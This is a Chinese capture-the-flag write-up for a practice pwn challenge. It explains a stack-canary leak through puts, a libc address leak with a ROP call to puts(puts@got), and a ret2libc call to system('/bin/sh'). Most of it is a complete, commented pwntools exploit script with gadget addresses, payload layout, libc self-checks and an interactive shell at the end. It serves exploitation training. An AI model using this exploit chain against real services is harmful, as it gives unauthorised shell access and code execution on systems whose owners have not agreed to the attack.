# pwn_19513 — canary 泄露 + libc 泄露 + ret2libc

> 平台：练习环境（地址已脱敏）
> 保护：Canary + No PIE

## 思路

1. 程序主流程有三段提示词、两次 `read(0, buf, 0x50)` 和一次 `puts(buf)`
2. **泄 canary**：第一次 read 后 `puts(buf)`，但 canary 低字节是 `\x00` 会截断，所以多喷 1 字节把 `\x00` 顶掉，`puts` 就能把 canary 一起打出来
3. **泄 libc**：带上 canary 构造 ROP，调 `puts(puts@got)` 打印真实地址，再返回到 main 开第二轮
4. **getshell**：第二轮用同一个 canary + `pop rdi; /bin/sh` + `system`

## 两个自检（很有用，能提前发现 libc 版本错）

- `leaked & 0xfff == puts_off & 0xfff`（libc 按页加载，低 12 位固定）
- `libc_base & 0xfff == 0`（基址必须页对齐）

## 完整 exp

```python
from pwn import *
import sys
context(arch="amd64", os="linux")
# context.log_level = "debug"   # 卡住时打开，能看清到底收到了什么

# =====================================================================
# 目标：main 里三段提示词 + 两次 read + 一次 puts
#   printf("Enter your name: ");  fgets(globalString, 20, stdin);   ← 提示词1（与 buf 无关）
#   printf("Introduce yourself: "); read(0, buf, 0x50); puts(buf);   ← 提示词2（泄 canary）
#   printf("Say something: ");      read(0, buf, 0x50);              ← 提示词3（打 payload）
# =====================================================================

# ============ 二选一 ============
io = remote("HOST:PORT", 19513)
# io = process("./pwn")

elf = ELF("./pwn")              # 填本地 pwn 文件名称
libc = ELF("./libc.so.6")       # ★ 本地 libc 文件，必须和远程一致

# =====================================================================
# ★ 阶段开关
#   True  = 只跑到"泄露 puts"，用来和本地 libc 校验版本对不对
#   False = 打完 getshell
#   注意：不管哪个阶段，libc 文件都必须先在目录里
# =====================================================================
LEAK_ONLY = True

# ---- 栈偏移：由 IDA 伪代码算出 ----
#   char buf[24];        // [rsp+0h]  [rbp-20h]   ← 缓冲区起始
#   unsigned __int64 v6; // [rsp+18h] [rbp-8h]    ← canary
OFF_CANARY = 0x18                   # 24 = 0x20 - 0x08
OFF_RET    = OFF_CANARY + 0x10      # 40，本题用不到，只当校验

# ---- gadget / 地址 ----
POP_RDI   = 0x40071e                # pop rdi ; ret
RET       = 0x400596                # 单独的 ret，做 16 字节栈对齐
MAIN_ADDR = 0x400737                # main 起始

# ---- 提示词（一字不差，从 IDA Strings 里抄）----
PROMPT1 = b"Enter your name: "
PROMPT2 = b"Introduce yourself: "
PROMPT3 = b"Say something: "

# =====================================================================
# ★ 关键改动：libc 偏移不再是手抄的数字，而是从本地文件自动读
#   pwntools 内部做的就是 readelf / strings 那两件事，不会抄错
# =====================================================================
PUTS_OFF  = libc.sym["puts"]
SYS_OFF   = libc.sym["system"]
BINSH_OFF = next(libc.search(b"/bin/sh"))
log.info("本地 libc 偏移: puts=%#x   system=%#x   binsh=%#x",
         PUTS_OFF, SYS_OFF, BINSH_OFF)


def round1_leak_canary():
    """
    提示词1 -> 随便给个名字推过去
    提示词2 -> 溢出一个字节顶掉 canary 低位的 \\x00，让后面的 puts(buf) 把 canary 一起打出来
    """
    io.recvuntil(PROMPT1)
    io.sendline(b"wb")                      # 与 buf 无关，只是把流程推过去

    io.recvuntil(PROMPT2)
    io.send(b"a" * (OFF_CANARY + 1))        # 注意 +1，多喷这一个字节才泄得出来
    io.recvuntil(b"a" * (OFF_CANARY + 1))   # 吃掉回显的填充
    canary = u64(b"\x00" + io.recv(7))      # 低字节被顶掉了，手动补回 \x00
    log.success("canary = %#x", canary)
    return canary


def leak_puts(canary):
    """
    提示词3 -> ROP: puts(puts@got) 打印 puts 真实地址，然后 ret 回 main 开第二轮
    """
    payload  = b"A" * OFF_CANARY
    payload += p64(canary)
    payload += p64(0)                       # saved rbp
    payload += p64(POP_RDI)
    payload += p64(elf.got["puts"])
    payload += p64(elf.plt["puts"])
    payload += p64(MAIN_ADDR)

    io.recvuntil(PROMPT3)
    io.send(payload)

    leaked = u64(io.recv(6).ljust(8, b"\x00"))   # libc 地址只有 6 字节有效
    log.success("leaked puts = %#x   low12 = %#x", leaked, leaked & 0xfff)
    return leaked


def check_libc(leaked):
    """
    ★ 自检一：本地 libc 版本对不对？
    原理：libc_base 一定是 0x1000 的整数倍（mmap 按页加载）
          所以  远程真实地址 & 0xfff  ==  libc 里 puts 偏移 & 0xfff
    对不上就是 libc 选错了，后面全白搭
    """
    remote_low = leaked & 0xfff
    local_low  = PUTS_OFF & 0xfff
    if remote_low != local_low:
        log.failure("libc 版本不匹配！")
        log.failure("  远程 puts 低12位  = %#x", remote_low)
        log.failure("  本地 libc 低12位  = %#x", local_low)
        log.failure("  -> 去 libc.rip 用 %#x 重新查版本，换一个 libc.so.6", remote_low)
        return False
    log.success("libc 版本校验通过（低12位都是 %#x）", remote_low)
    return True


def getshell(canary, libc_base):
    """第二轮：同样的三段提示词走一遍，最后打 system('/bin/sh')"""
    system = libc_base + SYS_OFF
    binsh  = libc_base + BINSH_OFF
    log.info("libc_base = %#x   system = %#x   binsh = %#x", libc_base, system, binsh)

    payload  = b"A" * OFF_CANARY
    payload += p64(canary)                  # 必须是同一个 canary，进程没换
    payload += p64(0)                       # saved rbp
    payload += p64(RET)                     # 16 字节栈对齐，崩在 movaps 就删掉这行
    payload += p64(POP_RDI)
    payload += p64(binsh)                   # rdi = "/bin/sh"
    payload += p64(system)                  # system("/bin/sh")

    io.recvuntil(PROMPT1)
    io.sendline(b"wb")
    io.recvuntil(PROMPT2)
    io.send(b"x")                           # 第二轮只求推进，别碰 canary
    io.recvuntil(PROMPT3)
    io.send(payload)


canary = round1_leak_canary()
leaked = leak_puts(canary)

if not check_libc(leaked):
    io.close()
    sys.exit(1)

if LEAK_ONLY:
    print()
    print("=" * 64)
    print("  leaked puts = %#x" % leaked)
    print("  low12       = %#x" % (leaked & 0xfff))
    print("  本地 libc 校验通过，把 LEAK_ONLY 改成 False 再跑")
    print("=" * 64)
else:
    libc_base = leaked - PUTS_OFF
    # ★ 自检二：libc 基址必须是页对齐（0x1000 的整数倍）
    #   不对齐 = 偏移取错了（libc 版本错 / 减错了符号）
    assert libc_base & 0xfff == 0, "libc_base 没有页对齐，说明偏取出错了"
    log.success("libc_base = %#x", libc_base)
    getshell(canary, libc_base)

io.interactive()

# ── 小抄：中文提示必须 .encode() ──────────────────────────────
# b'请选择操作：'         ❌ SyntaxError：bytes 字面量只允许 ASCII
# '请选择操作：'.encode()  ✅ 先 str 再编码成 bytes（默认 utf-8）
```
